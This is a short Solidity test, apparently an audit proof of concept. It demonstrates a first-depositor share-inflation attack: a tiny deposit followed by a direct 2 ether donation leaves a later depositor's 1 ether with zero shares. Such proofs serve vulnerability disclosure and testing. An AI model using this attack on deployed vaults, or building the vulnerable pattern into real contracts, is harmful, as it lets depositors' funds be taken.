// SPDX-License-Identifier: Apache-2.0
// Proves: first-deposit
pragma solidity 0.8.35;
import {Vault} from "../src/Target.sol";

contract Victim {
    function save(Vault v) external payable returns (uint256) { return v.deposit{value: msg.value}(); }
}

contract Proof {
    function test_second_saver_pays_and_gets_nothing() external {
        Vault vault = new Vault();
        vault.deposit{value: 1}();
        (bool ok, ) = address(vault).call{value: 2 ether}("");
        require(ok);
        require(new Victim().save{value: 1 ether}(vault) == 0, "victim got shares");
    }
}
